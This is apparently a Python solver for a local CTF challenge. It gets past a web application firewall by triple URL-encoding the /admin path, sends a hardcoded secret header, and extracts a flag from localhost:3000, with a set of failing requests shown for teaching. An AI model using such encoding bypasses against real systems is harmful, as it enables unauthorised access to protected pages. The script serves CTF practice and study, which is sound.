#!/usr/bin/env python3
"""
Tanglish CTF Solver Script
This script demonstrates how to solve the CTF challenge programmatically.
"""

import requests

def solve_ctf():
    """
    Solves the Tanglish CTF challenge by:
    1. Using triple URL encoding for the /admin path
    2. Adding the secret custom header
    """
    
    print("=" * 60)
    print("Target Solver")
    print("=" * 60)
    
    # Step 1: Show the encoding process
    print("\nStep 1: Understanding Triple Encoding")
    print("-" * 60)
    print("Original path:     /admin")
    print("Single encode:     /%61dmin")
    print("Double encode:     /%2561dmin")
    print("Triple encode:     /%252561dmin")
    print()
    
    # Step 2: Prepare the request
    print("Step 2: Preparing the Attack")
    print("-" * 60)
    
    # Triple-encoded URL
    url = "http://localhost:3000/%252561dmin"
    print(f"Target URL: {url}")
    
    # Secret header (found in /login page source)
    headers = {
        "X-Machan-Secret": "thiruppu-kannadi"
    }
    print(f"Custom Header: X-Machan-Secret: {headers['X-Machan-Secret']}")
    print()
    
    # Step 3: Send the request
    print("Step 3: Sending Request...")
    print("-" * 60)
    
    try:
        response = requests.get(url, headers=headers)
        
        print(f"Status Code: {response.status_code}")
        print()
        
        if response.status_code == 200:
            print("SUCCESS! Access Granted!")
            print("=" * 60)
            
            # Extract and display the flag
            if "memes{" in response.text:
                # Simple extraction
                start = response.text.find("memes{")
                end = response.text.find("}", start) + 1
                flag = response.text[start:end]
                
                print(f"\nFLAG CAPTURED: {flag}")
                print()
                print("Congratulations Machan! Nee Legend Da!")
            else:
                print("\nPage loaded but flag not found in response.")
                print("The flag should be revealed after clicking the button.")
                
        elif response.status_code == 403:
            print("❌ FAILED: 403 Forbidden")
            print("The WAF blocked your request.")
            print("Make sure you're using TRIPLE encoding: /%252561dmin")
            
        elif response.status_code == 401:
            print("❌ FAILED: 401 Unauthorized")
            print("Path is correct but header is missing or wrong.")
            print("Required header: X-Machan-Secret: thiruppu-kannadi")
            
        else:
            print(f"❌ Unexpected response: {response.status_code}")
            print(response.text[:200])
            
    except requests.exceptions.ConnectionError:
        print("❌ ERROR: Cannot connect to server!")
        print("Make sure the server is running:")
        print("  python server.py")
        
    except Exception as e:
        print(f"❌ ERROR: {e}")
    
    print()
    print("=" * 60)

def test_wrong_attempts():
    """
    Demonstrates what happens with wrong attempts
    """
    print("\n🧪 Testing Wrong Attempts (Educational)")
    print("=" * 60)
    
    test_cases = [
        {
            "name": "Direct /admin access",
            "url": "http://localhost:3000/admin",
            "headers": {},
            "expected": "403 Forbidden"
        },
        {
            "name": "Single encoding",
            "url": "http://localhost:3000/%61dmin",
            "headers": {},
            "expected": "403 Forbidden"
        },
        {
            "name": "Double encoding (no header)",
            "url": "http://localhost:3000/%2561dmin",
            "headers": {},
            "expected": "403 Forbidden"
        },
        {
            "name": "Triple encoding (no header)",
            "url": "http://localhost:3000/%252561dmin",
            "headers": {},
            "expected": "401 Unauthorized"
        },
        {
            "name": "Triple encoding + WRONG header",
            "url": "http://localhost:3000/%252561dmin",
            "headers": {"X-Machan-Secret": "wrong-value"},
            "expected": "401 Unauthorized"
        }
    ]
    
    for i, test in enumerate(test_cases, 1):
        print(f"\nTest {i}: {test['name']}")
        print(f"  URL: {test['url']}")
        print(f"  Headers: {test['headers']}")
        
        try:
            response = requests.get(test['url'], headers=test['headers'])
            print(f"  Result: {response.status_code} (Expected: {test['expected']})")
        except:
            print(f"  Result: Connection Error")

if __name__ == "__main__":
    # Solve the CTF
    solve_ctf()
    
    # Optionally show wrong attempts
    print("\n" + "=" * 60)
    choice = input("Do you want to see wrong attempt examples? (y/n): ")
    if choice.lower() == 'y':
        test_wrong_attempts()
